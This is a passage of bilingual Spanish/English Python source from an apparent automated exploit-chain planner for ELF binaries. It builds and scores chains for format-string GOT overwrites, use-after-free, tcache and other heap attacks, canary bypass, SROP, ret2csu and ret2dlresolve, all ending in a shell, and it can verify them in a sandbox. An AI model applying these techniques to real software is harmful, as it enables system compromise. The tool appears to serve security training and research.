            ChainStep("vuln", L("Escritura sin comprobar (write-what-where)", "Unchecked write (write-what-where)"),
                      L("`table[idx] = val` sin comprobar idx: escritura arbitraria relativa a table",
                        "`table[idx] = val` with no bounds check: arbitrary write relative to table")),
            ChainStep("primitive", L("Aritmetica de direcciones (sin PIE, sin fuga)", "Address arithmetic (no PIE, no leak)"),
                      L("idx = (direccion_GOT - direccion_table) / 8: ambas son fijas y conocidas",
                        "idx = (GOT_address - table_address) / 8: both are fixed and known")),
            ChainStep("target", "GOT = win()",
                      L("se escribe win() en la entrada GOT que el binario llama a continuacion (puts/printf)",
                        "win() is written into the GOT entry the binary calls next (puts/printf)"),
                      addr=f.get("win"), regs={"rip": hex(f["win"]) if f.get("win") else "?"})]
        _score(c)
        if verify and _should_attempt_verify(c, f):
            c.sim_result, c.verified, c.proof = _verify_chain(binary, "wow_got", f, lang)
        chains.append(c)

    # 7) format-string: printf(buf) con buf controlado -> escritura %n sobre printf@GOT=system,
    # sin necesitar win() ni una fuga externa (la libc/base se resuelven localmente en el
    # sandbox). No requiere PIE=False: el driver resuelve la base cargada via io.libs().
    if f.get("printf"):
        c = ExploitChain(name="format-string", target="printf@GOT = system")
        c.requirements = [
            _req(f.get("printf"), "printf(buf) con el formato controlado por la entrada",
                 "printf(buf) with the format string attacker-controlled", lang),
            _req(True, "printf@GOT alcanzable para sobrescritura (%n)",
                 "printf@GOT reachable for overwrite (%n)", lang)]
        c.mitigations, c.break_points = _mitig_breakpoints(f, False, lang)
        c.steps = [
            ChainStep("vuln", L("Format-string", "Format string"),
                      L("`printf(buf)` con buf tomado directamente de la entrada del usuario",
                        "`printf(buf)` with buf taken directly from user input")),
            ChainStep("primitive", L("Escritura arbitraria (%n)", "Arbitrary write (%n)"),
                      L("se localiza el indice de argumento de buf (%N$p) y se construye el "
                        "payload %n para escribir en printf@GOT",
                        "locate buf's argument index (%N$p) and build the %n payload to write "
                        "to printf@GOT")),
            ChainStep("target", "printf@GOT = system",
                      L("la siguiente llamada printf(entrada) se convierte en system(entrada): "
                        "se envia '/bin/sh' para obtener shell",
                        "the next printf(input) call becomes system(input): send '/bin/sh' for a shell"))]
        _score(c)
        if verify and _should_attempt_verify(c, f):
            c.sim_result, c.verified, c.proof = _verify_chain(binary, "fmt_got", f, lang)
        chains.append(c)

    # 8) UAF por reutilizacion de chunk (puntero a funcion en offset 0, sin envenenar tcache):
    # free() no anula el puntero -> un malloc posterior del mismo tamano recicla ese chunk (LIFO
    # de tcache) -> el atacante escribe la struct reciclada -> la funcion se secuestra al usar el
    # puntero colgante. Distinto de uaf_tcache (chain 5): no hace falta doble-free ni fabricar un
    # chunk falso en una direccion arbitraria, solo que el tamano coincida.
    if f.get("uaf_fnptr_ok"):
        c = ExploitChain(name="uaf funcptr-hijack", target="funcptr -> win()")
        c.requirements = [
            _req(f.get("win") is not None, "funcion objetivo win()/giveshell en el binario",
                 "target function win()/giveshell in the binary", lang),
            _req(True, "simbolos win + malloc + free, y free() no anula el puntero (UAF real)",
                 "win + malloc + free symbols, and free() does not null the pointer (real UAF)", lang)]
        c.mitigations, c.break_points = _mitig_breakpoints(f, False, lang)
        c.steps = [
            ChainStep("vuln", L("Use-after-free (puntero colgante)", "Use-after-free (dangling pointer)"),
                      L("free() libera el objeto pero no anula el puntero que lo referencia",
                        "free() releases the object but does not null the pointer to it")),
            ChainStep("primitive", L("Reutilizacion de chunk (tcache LIFO)", "Chunk reuse (tcache LIFO)"),
                      L("un malloc posterior del MISMO tamano recicla el chunk liberado: se "
                        "sobrescribe con datos controlados por el atacante",
                        "a later malloc of the SAME size reclaims the freed chunk: it is "
                        "overwritten with attacker-controlled data")),
            ChainStep("target", "funcptr = win()",
                      L("el puntero a funcion en offset 0 de la struct reciclada apunta ahora a "
                        "win(); usar el objeto colgante lo dispara",
                        "the function pointer at offset 0 of the reclaimed struct now points to "
                        "win(); using the dangling object triggers it"),
                      addr=f.get("win"), regs={"rip": hex(f["win"]) if f.get("win") else "?"})]
        _score(c)
        if verify and _should_attempt_verify(c, f):
            c.sim_result, c.verified, c.proof = _verify_chain(binary, "uaf_fnptr", f, lang)
        chains.append(c)

    # 10) tcache dup (double-free + UAF write) -> GOT alineada a 16 bytes = system(): para
    # glibc >= 2.34 sin __free_hook/__malloc_hook y sin win()/system() en el binario. La unica
    # defensa activa es el campo `key` aleatorizado de tcache (deteccion de double-free), y con
    # una escritura UAF basta con corromperlo con cualquier valor para saltarsela -- no hace
    # falta adivinarlo. La unica comprobacion real que queda al popear la direccion envenenada
    # es que este alineada a 16 bytes (no que el contenido en direccion-8 parezca un tamano de
    # chunk valido). system() se resuelve desde la libc local del proceso (sandbox controlado).
    if f.get("tcache_dup_ok"):
        c = ExploitChain(name="tcache dup", target="free@GOT = system()")
        c.requirements = [
            _req(True, "simbolos malloc + free, sin win() (si lo hay, hay tecnicas mas directas)",
                 "malloc + free symbols, no win() (if present, more direct techniques apply)", lang),
            _req(True, "free() no comprueba double-free antes de una escritura UAF que pueda corromper `key`",
                 "free() has no double-free check that a UAF write can't defeat by corrupting `key`", lang)]
        c.mitigations, c.break_points = _mitig_breakpoints(f, False, lang)
        c.steps = [
            ChainStep("vuln", L("Double-free + escritura UAF", "Double-free + UAF write"),
                      L("free() no anula el puntero; un edit posterior escribe en el chunk ya liberado",
                        "free() does not null the pointer; a later edit writes into the already-freed chunk")),
            ChainStep("primitive", L("Tcache dup (bypass del campo key)", "Tcache dup (key field bypass)"),
                      L("se corrompe `key` (no hace falta conocer su valor real) para pasar la "
                        "comprobacion de double-free, y se envenena `next` (safe-linking, "
                        "calculable sin fuga con ASLR desactivado) hacia una GOT alineada a 16 bytes",
                        "corrupt `key` (its real value is irrelevant) to pass the double-free "
                        "check, and poison `next` (safe-linking, computable without a leak since "
                        "ASLR is off) toward a 16-byte-aligned GOT entry")),
            ChainStep("target", "free@GOT = system()",
                      L("la siguiente reserva devuelve la propia entrada GOT de free y escribe "
                        "system() ahi; el binario llama a free() sobre una nota con contenido "
                        "'/bin/sh', ejecutando system('/bin/sh')",
                        "the next allocation returns free's own GOT entry and writes system() "
                        "there; the binary's own free() call on a '/bin/sh'-content note runs "
                        "system('/bin/sh')"))]
        _score(c)
        if verify and _should_attempt_verify(c, f):
            c.sim_result, c.verified, c.proof = _verify_chain(binary, "tcache_dup", f, lang)
        chains.append(c)

    # 10b) familias de heap modernas con verificador dedicado (house-of-force/spirit/einherjar/
    # botcake, largebin attack y tcache-stashing-unlink). Son de forma de practica: el overflow/
    # corrupcion aterriza un chunk (o una escritura de puntero) en un objetivo elegido -> se hijackea
    # un puntero de funcion -> shell. Antes eran verificadores sueltos (autohof/autohos/...); aqui se
    # exponen como CADENAS del grafo y, con verify=True, se ejecutan en el sandbox (ASLR off, forma
    # de practica). Cada una resuelve el chequeo de glibc que la mitiga (o lo reproduce en el binario).
    _HEAP_FAMILIES = [
        ("hof_ok", "hof", "house-of-force",
         L("Top-chunk corrompible (overflow en el chunk superior)", "Corruptible top chunk (overflow into the wrap chunk)"),
         L("se sobrescribe el tamano del top chunk con un valor enorme; una peticion 'huge' (con "
           "wraparound) mueve `top` a &handler; glibc>=2.29 chequea el tamano del top -> reproducido "
           "en el asignador del binario", "overwrite the top-chunk size with a huge value; a 'huge' "
           "request (with wraparound) moves `top` to &handler; glibc>=2.29 checks the top size -> "
           "reproduced in the binary's allocator")),
        ("hos_ok", "hos", "house-of-spirit",
         L("Chunk falso liberado al tcache", "Fake chunk freed into the tcache"),
         L("se forja un chunk falso en memoria controlada y se libera: entra al tcache de glibc real "
           "(verificado en 2.39); el siguiente malloc lo devuelve -> escritura sobre &handler",
           "forge a fake chunk in controlled memory and free it: it enters the real glibc tcache "
           "(verified on 2.39); the next malloc returns it -> write over &handler")),
        ("hoe_ok", "hoe", "house-of-einherjar",
         L("Consolidacion hacia atras (prev_size forjado + PREV_INUSE limpio)", "Backward consolidation (forged prev_size + cleared PREV_INUSE)"),
         L("al liberar, la consolidacion hacia atras fusiona con un chunk falso en &handler-0x10; el "
           "siguiente malloc devuelve &handler -> escritura -> hijack",
           "on free, backward consolidation merges with a fake chunk at &handler-0x10; the next "
           "malloc returns &handler -> write -> hijack")),
        ("botcake_ok", "botcake", "house-of-botcake",
         L("Doble-free enrutado por la unsorted bin", "Double-free routed through the unsorted bin"),
         L("consolidar dos chunks en la unsorted bin limpia la `key` del tcache, permitiendo un "
           "doble-free que solapa chunks; se envenena el fd (safe-linked) hacia &handler. glibc real "
           "2.39", "consolidating two chunks through the unsorted bin clears the tcache `key`, "
           "enabling a double-free that overlaps chunks; poison the (safe-linked) fd toward "
           "&handler. real glibc 2.39")),
        ("largebin_ok", "largebin", "largebin attack",
         L("bk_nextsize corrupto en una largebin", "Corrupted bk_nextsize in a largebin"),
         L("una insercion en largebin con bk_nextsize corrupto ejecuta "
           "`victim->bk_nextsize->fd_nextsize = victim`: escritura de puntero arbitraria -> `slot` "
           "apunta a un chunk controlado -> hijack. glibc>=2.30 añade un chequeo -> reproducido",
           "a largebin insertion with a corrupted bk_nextsize runs "
           "`victim->bk_nextsize->fd_nextsize = victim`: arbitrary pointer write -> `slot` points at "
           "a controlled chunk -> hijack. glibc>=2.30 adds a check -> reproduced")),
        ("homind_ok", "homind", "house-of-mind",
         L("ar_ptr de heap_info corrompido (seleccion de arena)", "Corrupted heap_info ar_ptr (arena selection)"),
         L("free() toma la arena de heap_for_ptr(p)->ar_ptr; con ar_ptr falso, la insercion en "
           "fastbin `arena->fastbinsY[idx]=chunk` escribe en una direccion elegida -> hijack",
           "free() takes the arena from heap_for_ptr(p)->ar_ptr; with a forged ar_ptr, the fastbin "
           "insertion `arena->fastbinsY[idx]=chunk` writes to a chosen address -> hijack")),
        ("fsop_ok", "fsop", "IO_FILE/FSOP",
         L("vtable de _IO_FILE reapuntada", "Repointed _IO_FILE vtable"),
         L("se sobrescribe fp->vtable a una vtable falsa; la operacion de flujo llama "
           "`vtable->__overflow(fp)` (vtable+0x18) = puntero del atacante -> control de flujo",
           "overwrite fp->vtable to a fake vtable; the stream op calls `vtable->__overflow(fp)` "
           "(vtable+0x18) = attacker pointer -> control flow")),
        ("fastdup_ok", "fastdup", "fastbin-dup",
         L("Doble-free en fastbin (A,B,A esquiva el chequeo ==fasttop)", "Fastbin double-free (A,B,A slips the ==fasttop check)"),
         L("tras el doble-free se envenena fd hacia un chunk falso (con size valido); una alloc "
           "posterior devuelve esa direccion -> hijack. Fastbin clasico pre-2.32 (sin safe-linking)",
           "after the double-free, fd is poisoned toward a fake chunk (with a valid size); a later "
           "alloc returns that address -> hijack. Classic pre-2.32 fastbin (no safe-linking)")),
        ("unlink_ok", "unlink", "unsafe-unlink",
         L("unlink() de un chunk con fd/bk forjados", "unlink() of a chunk with forged fd/bk"),
         L("fd=&ptr-0x18, bk=&ptr-0x10 satisfacen el chequeo 2.3.4+ (`FD->bk==P && BK->fd==P`) y "
           "unlink deja ptr=&ptr-0x18; editar a traves de ptr redirige ptr a &handler y luego "
           "escribe win -> hijack", "fd=&ptr-0x18, bk=&ptr-0x10 satisfy the 2.3.4+ check "
           "(`FD->bk==P && BK->fd==P`) and unlink leaves ptr=&ptr-0x18; editing through ptr "
           "redirects ptr to &handler and then writes win -> hijack")),
        ("hoc_ok", "hoc", "house-of-corrosion",
         L("global_max_fast corrompido (free grande tratado como fastbin)", "Corrupted global_max_fast (a large free treated as a fastbin free)"),
         L("con global_max_fast enorme, free() indexa `fastbinsY[(size-0x20)>>4]` sin cota: un "
           "`size` elegido alias-a una direccion arbitraria y la insercion escribe &chunk ahi -> "
           "hijack. glibc real encadena hacia _IO_list_all/stdout -> reproducido en el binario",
           "with a huge global_max_fast, free() indexes `fastbinsY[(size-0x20)>>4]` unbounded: a "
           "chosen `size` aliases an arbitrary address and the insertion writes &chunk there -> "
           "hijack. real glibc chains it into _IO_list_all/stdout -> reproduced in the binary")),
        ("stash_ok", "stash", "tcache stashing unlink",
         L("Stash de smallbin->tcache con bk corrupto", "Smallbin->tcache stash with a corrupted bk"),
         L("al servir de la smallbin con hueco en el tcache, glibc 'stashea' los restantes; con un "
           "bk corrupto, un chunk FALSO entra al tcache y el siguiente alloc devuelve una direccion "
           "elegida. Satisface el chequeo >=2.31 `bck->fd==tc_victim` (disparo via calloc)",
           "when serving from the smallbin with tcache room, glibc stashes the rest; with a "
           "corrupted bk a FAKE chunk enters the tcache and the next alloc returns a chosen address. "
           "Satisfies the >=2.31 `bck->fd==tc_victim` check (calloc trigger)")),
    ]
    for _flag, _kind, _name, _vuln, _prim in _HEAP_FAMILIES:
        if not f.get(_flag):
            continue
        c = ExploitChain(name=_name, target="win() via hijacked function pointer")
        c.requirements = [
            _req(f.get("win") is not None, "funcion objetivo win() en el binario",
                 "target function win() in the binary", lang),
            _req(True, "forma de practica del heap (simbolos del asignador + puntero hijackeable)",
                 "practice heap shape (allocator symbols + a hijackable pointer)", lang),
            _req(f.get("pie") is not True, "objetivo en direccion fija (no-PIE, ASLR off en sandbox)",
                 "target at a fixed address (non-PIE, ASLR off in the sandbox)", lang)]
        c.mitigations, c.break_points = _mitig_breakpoints(f, False, lang)
        c.steps = [
            ChainStep("vuln", _vuln, ""),
            ChainStep("primitive", L("Primitiva de heap moderna", "Modern heap primitive"), _prim),
            ChainStep("target", "win() via &handler",
                      L("la asignacion controlada devuelve el puntero de funcion; se escribe win() "
                        "ahi y el binario lo invoca -> shell",
                        "the controlled allocation returns the function pointer; win() is written "
                        "there and the binary invokes it -> shell"),
                      addr=f.get("win"), regs={"rip": hex(f["win"]) if f.get("win") else "?"})]
        _score(c)
        if verify and _should_attempt_verify(c, f):
            c.sim_result, c.verified, c.proof = _verify_chain(binary, _kind, f, lang)
        chains.append(c)

    # 11) bypass de stack canary: fuga del canary (via %s tras sobrescribir su LSB nulo) ->
    # reescritura del mismo canary -> overflow hasta win(). Solo tiene sentido cuando el canary
    # esta ACTIVO (si no, ret2win directo basta) y existe win(). A diferencia del resto de cadenas
    # de overflow, esta NO queda bloqueada por el canary: su driver (autocanary) lo filtra y lo
    # reescribe, de modo que el canary es su precondicion, no su punto de rotura.
    if f.get("canary") is True and f.get("win") is not None:
        c = ExploitChain(name="canary bypass", target="win()")
        winaddr = f.get("win") or 0
        c.requirements = [
            _req(True, "stack canary ACTIVO (precondicion de esta tecnica)",
                 "stack canary ON (precondition for this technique)", lang),
            _req(True, "primitiva de fuga: un `%s`/eco del buffer desbordable que imprima tras "
                 "sobrescribir el LSB nulo del canary",
                 "leak primitive: a `%s`/echo of the overflowable buffer that prints after "
                 "overwriting the canary's null LSB", lang),
            _req(True, "funcion objetivo win()/giveshell en el binario",
                 "target function win()/giveshell in the binary", lang)]
        c.regs_needed = []
        # el canary deja de ser un break_point para ESTA cadena (se filtra y reescribe)
        c.mitigations, _ = _mitig_breakpoints(f, True, lang)
        c.break_points = []
        c.steps = [
            ChainStep("vuln", ovf,
                      L("se sobrescribe SOLO el LSB nulo del canary con un byte no nulo",
                        "overwrite ONLY the canary's null LSB with a non-zero byte"),
                      stack=L("el %s posterior continua e imprime los 7 bytes altos del canary",
                              "the following %s keeps going and prints the upper 7 canary bytes")),
            ChainStep("primitive", L("Fuga del canary", "Canary leak"),
                      L("canary = 0x00 | (7 bytes filtrados); el LSB del canary de glibc es siempre 0x00",
                        "canary = 0x00 | (7 leaked bytes); glibc's canary LSB is always 0x00"),
                      regs={"canary": L("recuperado", "recovered")}),
            ChainStep("gadget", "ret",
                      L("slot `ret` opcional para alinear la pila a 16B si win() llama a system()",
                        "optional `ret` slot to 16B-align the stack if win() calls system()")),
            ChainStep("target", "win()",
                      L(f"2do overflow: reescribe el MISMO canary (pasa la comprobacion), rellena "
                        f"el rbp guardado y retorna a win() en {hex(winaddr)}",
                        f"2nd overflow: rewrite the SAME canary (check passes), fill saved rbp and "
                        f"return to win() at {hex(winaddr)}"),
                      addr=winaddr or None, regs={"rip": hex(winaddr)})]
        _apply_badchars(c, [f.get("win")] if f.get("win") else [], _badset, _sink, lang)
        _score(c)
        if verify and _should_attempt_verify(c, f, allow_canary=True):
            c.sim_result, c.verified, c.proof = _verify_chain(binary, "canary", f, lang)
        chains.append(c)

    # 11b) SROP: binario no-PIE pobre en gadgets con `pop rax; ret` + un gadget `syscall` + una
    # cadena '/bin/sh'. Un rt_sigreturn (RAX=15) restaura TODO el banco de registros desde un frame
    # forjado -> execve('/bin/sh',0,0), sin necesitar pop rdi/rsi/rdx. Ruta natural cuando la
    # cadena execve normal no puede fijar los registros de argumentos.
    _g_rax = _best_for(gadgets, "rax")
    _g_sys = next((g for g in gadgets if g.kind == "syscall"), None)
    if (not f.get("pie") and f.get("win") is None and f.get("binsh") is not None
            and _g_rax and _g_sys):
        c = ExploitChain(name="SROP", target="execve('/bin/sh',0,0) via sigreturn")
        c.requirements = [
            _req(rip, "control de RIP", "RIP control", lang),
            _req(bool(_g_rax), "gadget `pop rax; ret` (RAX=15 sigreturn / 59 execve)",
                 "gadget `pop rax; ret` (RAX=15 sigreturn / 59 execve)", lang),
            _req(bool(_g_sys), "gadget `syscall`", "gadget `syscall`", lang),
            _req(f.get("binsh") is not None, "cadena '/bin/sh' en el binario (direccion fija, no-PIE)",
                 "'/bin/sh' string in the binary (fixed address, no-PIE)", lang)]
        c.regs_needed = ["rax"]
        c.gadgets_used = [g.addr for g in (_g_rax, _g_sys) if g]
        c.mitigations, c.break_points = _mitig_breakpoints(f, True, lang)
        c.steps = [
            ChainStep("vuln", ovf, L("controla la direccion de retorno", "controls the return address")),
            ChainStep("gadget", "pop rax; ret",
                      (_g_rax.text if _g_rax else L("AUSENTE", "ABSENT")),
                      addr=_g_rax.addr if _g_rax else None, regs={"rax": "15 (rt_sigreturn)"}),
            ChainStep("gadget", "syscall",
                      L("rt_sigreturn: el kernel restaura TODO el frame sigcontext desde la pila",
                        "rt_sigreturn: the kernel restores the WHOLE sigcontext frame from the stack"),
                      addr=_g_sys.addr if _g_sys else None),
            ChainStep("target", "execve('/bin/sh',0,0)",
                      L("el frame forjado fija RAX=59, RDI=&'/bin/sh', RSI=RDX=0, RIP=syscall",
                        "the forged frame sets RAX=59, RDI=&'/bin/sh', RSI=RDX=0, RIP=syscall"),
                      regs={"rax": "59", "rdi": "&'/bin/sh'", "rsi": "0", "rdx": "0"})]
        _apply_badchars(c, [g.addr for g in (_g_rax, _g_sys) if g] + [f.get("binsh")], _badset, _sink, lang)
        _score(c)
        if verify and _should_attempt_verify(c, f):
            c.sim_result, c.verified, c.proof = _verify_chain(binary, "srop", f, lang)
        chains.append(c)

    # 11c) ret2csu: binario x86-64 no-PIE con los gadgets universales de __libc_csu_init (detectados
    # en el arsenal) -> controla rdi/rsi/rdx y hace una llamada indirecta SIN pop rsi/rdx directos.
    _csu = (_arsenal.get("ret2csu") if _bits == 64 else None)
    if _csu and _csu.get("complete") and not f.get("pie"):
        c = ExploitChain(name="ret2csu", target="call(target, arg1, arg2, arg3)")
        c.requirements = [
            _req(rip, "control de RIP", "RIP control", lang),
            _req(True, f"gadget1 (pop rbx..r15) @ {_csu.get('gadget1')}",
                 f"gadget1 (pop rbx..r15) @ {_csu.get('gadget1')}", lang),
            _req(True, f"gadget2 (mov rdx,r15; mov rsi,r14; mov edi,r13d; call [r12+rbx*8]) @ {_csu.get('gadget2')}",
                 f"gadget2 (mov rdx,r15; mov rsi,r14; mov edi,r13d; call [r12+rbx*8]) @ {_csu.get('gadget2')}", lang),
            _req(True, "puntero a funcion conocido para `call [r12+rbx*8]` (p.ej. GOT/.data)",
                 "a known function pointer for `call [r12+rbx*8]` (e.g. GOT/.data)", lang)]
        c.regs_needed = ["rdi", "rsi", "rdx"]
        c.mitigations, c.break_points = _mitig_breakpoints(f, True, lang)
        c.constraints.append(L(
            "arg1 pasa por edi (mov edi, r13d): se trunca a 32 bits; requiere alinear la pila 16B "
            "(ret-slide) antes de llamar a funciones glibc (MOVAPS)",
            "arg1 goes through edi (mov edi, r13d): truncated to 32 bits; needs 16B stack alignment "
            "(a ret-slide) before calling glibc functions (MOVAPS)"))
        c.steps = [
            ChainStep("vuln", ovf, L("controla la direccion de retorno", "controls the return address")),
            ChainStep("gadget", "gadget1 (pop rbx,rbp,r12,r13,r14,r15)",
                      L("rbx=0, rbp=1, r12=&fnptr, r13=arg1, r14=arg2, r15=arg3",
                        "rbx=0, rbp=1, r12=&fnptr, r13=arg1, r14=arg2, r15=arg3"),
                      addr=int(_csu["gadget1"], 16),
                      regs={"rbx": "0", "r12": "&fnptr", "r13": "arg1", "r14": "arg2", "r15": "arg3"}),
            ChainStep("gadget", "gadget2 (mov rdx,r15; mov rsi,r14; mov edi,r13d; call [r12+rbx*8])",
                      L("fija rdx=r15, rsi=r14, edi=r13d y llama a fnptr",
                        "sets rdx=r15, rsi=r14, edi=r13d and calls fnptr"),
                      addr=int(_csu["gadget2"], 16),
                      regs={"rdi": "arg1", "rsi": "arg2", "rdx": "arg3"}),
            ChainStep("target", "target(arg1, arg2, arg3)",
                      L("llamada con los 3 argumentos controlados", "call with all 3 arguments controlled"))]
        _score(c)
        if verify and _should_attempt_verify(c, f):
            c.sim_result, c.verified, c.proof = _verify_chain(binary, "csu", f, lang)
        chains.append(c)

    # 12) ret2dlresolve: dinamico no-PIE, Partial RELRO, SIN win()/system() ni leak. Se forjan las
    # estructuras del enlazador dinamico (Elf64_Rela/Sym/Str) para que resuelva y llame a
    # system('/bin/sh') sin fugar libc. No aplica a estaticos (no hay resolver) ni a Full RELRO
    # (BIND_NOW resuelve todo al cargar). Es ruta de ultimo recurso cuando no hay win/system/leak.
    if (not f.get("pie") and f.get("static") is not True and str(f.get("relro", "")).lower() != "full"
            and f.get("win") is None and f.get("system") is None):
        c = ExploitChain(name="ret2dlresolve", target="system('/bin/sh') (sin leak)")
        c.requirements = [
            _req(rip, "control de RIP", "RIP control", lang),
            _req(True, "binario dinamico no-PIE (direcciones fijas, resolver perezoso presente)",
                 "dynamic no-PIE binary (fixed addresses, lazy resolver present)", lang),
            _req(str(f.get("relro", "")).lower() != "full",
                 "RELRO parcial/none (Full RELRO elimina la resolucion perezosa)",
                 "Partial/no RELRO (Full RELRO removes lazy resolution)", lang),
            _req(True, "gadgets para read(0, data) (pop rdi/rsi/rdx)",
                 "gadgets for read(0, data) (pop rdi/rsi/rdx)", lang)]
        c.mitigations, c.break_points = _mitig_breakpoints(f, True, lang)
        c.steps = [
            ChainStep("vuln", ovf, L("controla la direccion de retorno", "controls the return address")),
            ChainStep("primitive", L("read(0, data) a region escribible", "read(0, data) into a writable region"),
                      L("una cadena ROP lee las estructuras forjadas del resolver a una direccion fija",
                        "a ROP chain reads the forged resolver structures to a fixed address")),
            ChainStep("gadget", L("forjar Elf64_Rela/Sym/Str", "forge Elf64_Rela/Sym/Str"),
                      L("indice de reubicacion que apunta a un simbolo 'system' falso",
                        "relocation index pointing at a fake 'system' symbol")),
            ChainStep("target", "system('/bin/sh')",
                      L("se invoca el stub PLT-0 (resolver) con el indice forjado -> resuelve y llama a system",
                        "call the PLT-0 resolver stub with the forged index -> resolves and calls system"))]
        _score(c)
        if verify and _should_attempt_verify(c, f):
            c.sim_result, c.verified, c.proof = _verify_chain(binary, "dlresolve", f, lang)
        chains.append(c)

    # sim_result por defecto (bilingue) para las no simuladas
    for ch in chains:
        if ch.sim_result == "no simulada":
            ch.sim_result = L("no simulada", "not simulated")
    # orden: factibles primero, luego por puntuacion tecnica
    # orden: VERIFICADAS primero (prueba real), luego factibles, luego por puntuacion tecnica
    chains.sort(key=lambda x: (not x.verified, not x.feasible, -x.score))
    an.chains = chains
    an.lang = lang
    an.graph = _build_graph(an)
    if not gadgets:
        an.note = L("sin gadgets enumerados (binario pequeno/dinamico); el analisis se basa en primitivas.",
                    "no gadgets enumerated (small/dynamic binary); the analysis relies on primitives.")
    return an


def analyze_arsenal(binary: str, reg=None, lang: str = "es") -> dict:
    """Superficie dedicada al arsenal ROP: enumera gadgets y devuelve el arsenal (control de
    registros, syscall, pivote, write-what-where, movimientos, cobertura execve, ret2csu,
    one_gadget) sin construir ni puntuar cadenas. Grounded; nada se ejecuta."""
    f = _facts(binary, reg)
    if f.get("bintype") not in (None, "elf"):
        return {"ok": True, "applicable": False, "arch": f.get("arch"),
                "note": (f"arsenal ROP no aplicable: binario {f.get('bintype')} "
                         f"({f.get('arch','?')}), no ELF/Linux x86" if lang == "es" else
                         f"ROP arsenal not applicable: {f.get('bintype')} "
                         f"({f.get('arch','?')}) binary, not ELF/Linux x86")}
    gadgets = _enum_gadgets(binary, bits=(32 if _is32(f.get("arch")) else 64))
    arsenal = _full_arsenal(binary, gadgets, f)
    return {"ok": True, "applicable": True, "arch": f.get("arch"),
            "static": f.get("static"), "pie": f.get("pie"), "arsenal": arsenal}


def render_arsenal(r: dict, lang: str = "es") -> str:
    es = lang == "es"
    out = ["## Arsenal ROP (estatico, fundamentado)\n"]
    if not r.get("ok"):
        return "\n".join(out + ["No disponible: " + (r.get("note") or "")])
    if not r.get("applicable"):
        return "\n".join(out + ["- " + (r.get("note") or "no aplicable")])
    ars = r.get("arsenal") or {}
    _b = ars.get("bits", 64)
    _order = _arg_regs(_b) + [_acc(_b)]
    out.append(f"- arquitectura: {r.get('arch')}  |  estatico: {r.get('static')}  |  PIE: {r.get('pie')}")
    out.append(f"- gadgets clasificados: {ars.get('total_gadgets', 0)}")
    argregs = ars.get("arg_regs") or {}
    if argregs:
        out.append(f"\n### Control de registros ({'syscall x86-32: ebx, ecx, edx, esi, edi, eax' if _b == 32 else 'SysV x86-64: rdi, rsi, rdx, rcx, r8, r9, rax'})")
        for rg in _order:
            g = argregs.get(rg)
            if g:
                cl = (" | clobbers: " + ", ".join(g["clobbers"])) if g.get("clobbers") else ""
                out.append(f"- **{rg.upper()}**: `{g['text']}` @ {g['addr']} (delta {g['delta']}B{cl})")
    if ars.get("syscall"):
        out.append(f"\n- **syscall**: `{ars['syscall']['text']}` @ {ars['syscall']['addr']}")
    if ars.get("pivot"):
        out.append(f"- **pivote de stack**: `{ars['pivot']['text']}` @ {ars['pivot']['addr']}")
    if ars.get("write"):
        out.append(f"- **write-what-where**: `{ars['write']['mem_write']}` @ {ars['write']['addr']}")
    moves = ars.get("moves") or []
    if moves:
        out.append("\n### Movimientos reg-a-reg (fijar registros sin `pop`)")
        for mv in moves[:10]:
            out.append(f"- {mv['move']}: `{mv['text']}` @ {mv['addr']}")
    cov = ars.get("execve_coverage") or {}
    if cov:
        mark = "COMPLETA" if cov.get("complete") else \
            f"parcial (tiene: {', '.join(cov.get('have') or []) or 'ninguno'})"
        _needtxt = "/".join(cov.get("need") or []) + ("+int0x80" if _b == 32 else "+syscall")
        out.append(f"\n### Cobertura execve-por-syscall ({_needtxt}): **{mark}**")
    csu = ars.get("ret2csu")
    if csu:
        out.append("\n### ret2csu (gadget universal __libc_csu_init)")
        out.append(f"- gadget1 (pop rbx..r15): {csu.get('gadget1')}")
        out.append(f"- gadget2 (mov rdx/rsi/edi; call [r12+rbx*8]): {csu.get('gadget2')}")
        out.append(f"- {'completo' if csu.get('complete') else 'parcial'}: controla rdi/rsi/rdx sin `pop` directos")
    og = ars.get("one_gadget")
    if og:
        out.append("\n### one_gadget (magic gadgets de libc estatica embebida)")
        if og.get("available"):
            out.append(f"- {og.get('count')} gadget(s): {', '.join(og.get('offsets') or [])}")
            out.append(f"- {og.get('note')}")
            out.append(f"- {og.get('constraints')}")
        else:
            out.append(f"- no disponible: {og.get('note')}")
    out.append("\n_fundamentado en el binario; presencia de gadgets/tecnicas, no cadenas verificadas_"
               if es else
               "\n_grounded in the binary; gadget/technique presence, not verified chains_")
    return "\n".join(out)


def _build_graph(an: ChainAnalysis) -> dict:
    """Grafo del explorador: nodo por primitiva/gadget/estado, arista por transicion. Nodo raiz
    de vulnerabilidad compartido y nodo objetivo compartido por objetivo igual."""
    nodes, edges = [], []
    ids = {}

    def node(nid, label, kind, detail="", regs=None, stack="", constraints="", verified=False):
        if nid not in ids:
            ids[nid] = True
            nodes.append({"id": nid, "label": label, "kind": kind, "detail": detail,
                          "regs": regs or {}, "stack": stack, "constraints": constraints,
                          "verified": verified})
        return nid

    es = getattr(an, "lang", "es") == "es"
    node("vuln", "Vulnerabilidad" if es else "Vulnerability", "vuln",
         "Desbordamiento de pila / control de retorno" if es else "Stack overflow / return control")
    for ci, c in enumerate(an.chains):
        prev = "vuln"
        for si, st in enumerate(c.steps):
            if st.kind == "vuln":
                continue
            nid = f"c{ci}s{si}"
            lbl = st.label + ("" if st.kind != "gadget" or st.addr is None else f"\n{hex(st.addr)}")
            # el nodo objetivo de una cadena VERIFICADA se marca y lleva la prueba concreta
            tgt_verified = st.kind == "target" and c.verified
            detail = st.detail
            if tgt_verified and c.proof:
                pr = c.proof
                detail = (detail + (" | " if detail else "")
                          + f"VERIFICADO: {pr.get('strategy','')} offset={pr.get('offset')}"
                          + (f" base={pr.get('base')}" if pr.get('base') else "")
                          + (f" win={pr.get('win')}" if pr.get('win') else "")
                          + f" (marcador {pr.get('marker','')})")
            node(nid, lbl + ("  [OK]" if tgt_verified else ""), st.kind, detail,
                 st.regs, st.stack, st.constraints, verified=tgt_verified)
            # arista rota si el gadget/simbolo falta (marcado como AUSENTE/ABSENT en ambos idiomas)
            bad = ("AUSENTE" in (st.detail or "")) or ("ABSENT" in (st.detail or "")) \
                or ("ausente" in (st.constraints or "")) or ("absent" in (st.constraints or ""))
            edges.append({"src": prev, "dst": nid, "chain": ci, "ok": not bad})
            prev = nid
    return {"nodes": nodes, "edges": edges}


import re as _re_cv


def _proof_from_pie(detail: str) -> dict:
    """Extrae offset/base/strategy de la linea 'VERIFIED off=.. base=0x.. strategy=..' de autopie."""
